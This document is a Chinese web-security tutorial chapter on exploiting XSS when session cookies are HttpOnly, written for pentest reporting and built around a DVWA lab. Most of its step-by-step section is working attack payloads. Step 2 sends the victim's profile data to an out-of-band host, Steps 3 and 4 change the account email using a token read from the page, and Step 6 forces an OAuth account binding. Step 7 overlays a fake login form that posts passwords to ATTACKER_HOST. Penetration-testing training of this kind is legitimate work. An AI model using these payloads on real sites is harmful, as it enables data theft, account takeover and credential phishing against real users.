HttpOnly 下的利用
========================================

本节导学
----------------------------------------
- 学完能做到：遇到 Cookie 带 ``HttpOnly``、读不到会话的站点，仍然用 XSS 完成一次有价值的影响证明：以受害者身份操作、或从侧信道拿到凭证。
- 前置知识：Cookie 属性与 ``document.cookie`` 的行为（见 ``xss/mitigation``）、同源与跨域请求（见 ``xss/sop``）、CSRF 与令牌的关系（见 ``vuln/api/token``）。
- 在真实工作中的位置：评审最常驳回的一句话是"Cookie 有 HttpOnly，所以 XSS 影响有限"。能拿出站内操作的证据，这个点在报告里才会被判为中高危。

原理
----------------------------------------
``HttpOnly`` 只做一件事：让 ``document.cookie`` 读不到该条 Cookie。
它不阻止浏览器在请求里自动带上这条 Cookie，也不阻止页面上的脚本发起同源请求。

类比：门禁卡放在你口袋里，别人掏不出来（读不到），但他可以推着你去刷卡（以你的身份发请求）。HttpOnly 管的是"掏卡"，不管"代刷"。

因果链：
1. 站点给会话 Cookie 加了 ``HttpOnly``，脚本读不到。
2. 但浏览器发同源请求时会自动附带该 Cookie，服务端照常认。
3. XSS 在目标源下执行，属于同源，于是可以调用站内任意接口。
4. 只要接口本身没有额外的 CSRF 令牌或二次确认，操作就会成功。

一句话判据：读不到凭证不等于做不了事。判断价值要问"以受害者身份能调用哪些接口"，而不是"能不能读到 Cookie"。

分类与判断
----------------------------------------
按"绕过的是什么"分四类，判据是"你要的产出是什么"：

- 站内操作：不需要凭证本身，直接调接口。判据是接口只靠 Cookie 鉴权。
- 凭证侧信道：从页面 DOM、回显、历史请求里找等价令牌。判据是页面里存在 CSRF token 或 API Key。
- 协议层泄露：借 TRACE、TRACK 或调试页让服务端把请求头回显出来。判据是这些方法或页面可用。
- 身份流转：伪造授权请求，把受害者账号绑到攻击者可控的第三方身份上。判据是站内有 OAuth 或第三方登录。

另有一类历史遗留：部分旧版本浏览器对 ``HttpOnly`` 处理不严，或插件能读到 Cookie。这类只在明确知道目标浏览器版本时才值得试。

前置知识速查
----------------------------------------
确认 Cookie 是否真的带 HttpOnly，别凭猜测：

::

    curl -sI http://TARGET/login | grep -i "set-cookie"
    应看到：Set-Cookie: SESSION=...; HttpOnly; Secure; SameSite=Lax

同源请求会自动带 Cookie，脚本无需接触它：

::

    fetch('/api/user/email', {credentials:'include'}).then(r=>r.json())
    // credentials:'include' 对同源不是必需，但写上更稳妥

页面内常驻的等价令牌，这类值读得到就能用：

::

    document.querySelector('meta[name=csrf-token]').content
    document.querySelector('input[name=_csrf]').value
    localStorage.getItem('access_token')

环境准备
----------------------------------------
起一个给会话 Cookie 加了 HttpOnly 的靶场（DVWA 默认就是）：

::

    docker run -d --name ho-lab -p PORT:80 vulnerables/web-dvwa

准备一个接收带外请求的地址（写作 OAST_DOMAIN），以及一个可控的第三方授权页（写作 ATTACKER_HOST），用于身份流转那一步。

分步实操
----------------------------------------
Step 1：确认读取被挡住
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：先证明读不到，这是后面所有论证的前提。

::

    <script>alert(document.cookie)</script>
    应看到：弹窗内容不含会话 Cookie（可能只有 theme、lang 一类非敏感项）
              或在 Application → Cookies 里看到该会话项的 HttpOnly 列被打勾

怎么判读：``document.cookie`` 里没有会话值，说明读取这条路封死。此时不要下结论说"影响有限"，继续往下走。

Step 2：以身份读取数据
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：用同源请求取页面拿不到的敏感数据。

::

    <script>fetch('/api/me').then(r=>r.text()).then(t=>
      new Image().src='http://OAST_DOMAIN/?d='+encodeURIComponent(t))</script>
    应看到：OAST_DOMAIN 收到包含当前用户资料（邮箱、手机号、余额）的请求

怎么判读：接口返回 200 且内容属于受害者，即证明"读不到 Cookie 也能拿数据"。这一步已经足以把危害从"弹窗"抬到"数据泄露"。

Step 3：以身份执行写操作
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：找一个有副作用的接口，用最小改动验证。

::

    <script>fetch('/api/profile',{method:'POST',credentials:'include',
      headers:{'Content-Type':'application/json'},
      body:JSON.stringify({email:'attacker@example.com'})})</script>
    应看到：返回 200，刷新个人资料页后邮箱已被修改

怎么判读：被 403 时看请求少了什么——多数是缺 CSRF 令牌。回到 Step 4 去页面里取令牌。带二次确认（短信、口令）的接口无法闭环，换目标接口。

Step 4：从页面里取等价令牌
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：接口要 CSRF token 时，token 通常就渲染在页面里，读它再用它。

::

    <script>
    var t=document.querySelector('meta[name=csrf-token]').content;
    fetch('/api/profile',{method:'POST',
      headers:{'Content-Type':'application/json','X-CSRF-Token':t},
      body:JSON.stringify({email:'attacker@example.com'})});
    </script>
    应看到：请求头里带上正确令牌，接口返回 200

怎么判读：令牌若与 Cookie 会话绑定，仍然可用——因为它就是从受害者会话里取的。这是 HttpOnly 场景下最稳的一条路。

Step 5：协议层回显
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：借历史方法与调试页把请求头（含 Cookie）回显出来。

::

    curl -s -X TRACE http://TARGET/ -H "Cookie: SESSION=test" -i
    应看到：响应体原样回显了请求行与全部请求头（含 Cookie）
              返回 405 说明服务端已禁用，这条路不通

再检查调试页：``phpinfo.php``、``/server-status``、``/actuator/env`` 一类页面会把请求头打到页面上，脚本读取 DOM 即可拿走 Cookie。

Step 6：身份流转（OAuth 与第三方登录）
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：站点有"绑定第三方账号"功能时，替受害者发起绑定，把账号接到攻击者可控的身份上。

::

    <script>location='https://TARGET/oauth/bind?provider=github&code=ATTACKER_CODE'</script>
    应看到：受害者的账号与 ATTACKER_HOST 侧的身份完成绑定；之后攻击者用自己的第三方账号即可登录

怎么判读：这条依赖绑定接口没有二次确认、且 code 可复用。判据是接口在已登录状态下直接接受外部传入的授权码。

Step 7：页面覆盖与钓鱼
~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~~
做什么：即使什么都读不到，也可以在原站点上覆盖一个登录框，把密码骗过来。

::

    <script>
    document.body.innerHTML='<form action="http://ATTACKER_HOST/collect" method=POST>'+
      '<h3>会话已过期，请重新登录</h3>'+
      '<input name=user placeholder=用户名><input name=pass type=password>'+
      '<button>登录</button></form>';
    </script>
    应看到：页面变成登录框，提交内容出现在 ATTACKER_HOST 的接收日志里

怎么判读：地址栏仍是目标域名，受害者难以分辨，这是 HttpOnly 场景下最容易成功的社工路径。

验证与判读
----------------------------------------
成功判据：能读到只属于受害者的数据，或能产生持久副作用，或能拿到等价令牌继续调用接口。三者任意一条成立，危害即成立。

失败时先查三件事：请求是否真的同源（注入点是否在 iframe 或另一个子域里）；``SameSite`` 是否挡住了跨站携带（同源请求不受影响，跨站的子资源与 POST 会）；接口是否有 CSRF 令牌或二次确认。

常见坑
----------------------------------------
- 看到 ``document.cookie`` 为空就写"无影响"。空只说明读不到，不代表调不动接口。
- 用跨域请求代替同源请求。``SameSite=Lax`` 与 CORS 会同时拦，判据完全不同。
- 把 ``Secure`` 当成读取保护。它只管传输，与脚本能否读无关。
- 老浏览器技巧当通用解。TRACE 在主流框架里默认关闭，先测再用。
- 写操作不留恢复手段。改邮箱、改密码这类验证要提前准备好回滚方式。

练习
----------------------------------------
1. 在 DVWA 里把会话 Cookie 设为 HttpOnly，用 ``fetch`` 读一次只有登录用户能看的数据。
2. 找一个带 CSRF token 的接口，用页面内读取的令牌完成一次写操作。
3. 用 TRACE 或调试页取回请求头；失败时说明是哪一层禁用它。
4. 综合题：目标 Cookie 为 ``HttpOnly; Secure; SameSite=Strict``，注入点在该站的一个子域上。判断哪些路径仍可用，并写出一条完整的验证链。

小结
----------------------------------------
HttpOnly 只挡读取；判价值看"以身份能调什么接口"；四条路是同源操作、页面内令牌、协议回显、身份流转。

参考链接
----------------------------------------
- `OWASP: HttpOnly <https://owasp.org/www-community/HttpOnly>`_
- `MDN: Set-Cookie <https://developer.mozilla.org/en-US/docs/Web/HTTP/Headers/Set-Cookie>`_
- `PortSwigger: CSRF <https://portswigger.net/web-security/csrf>`_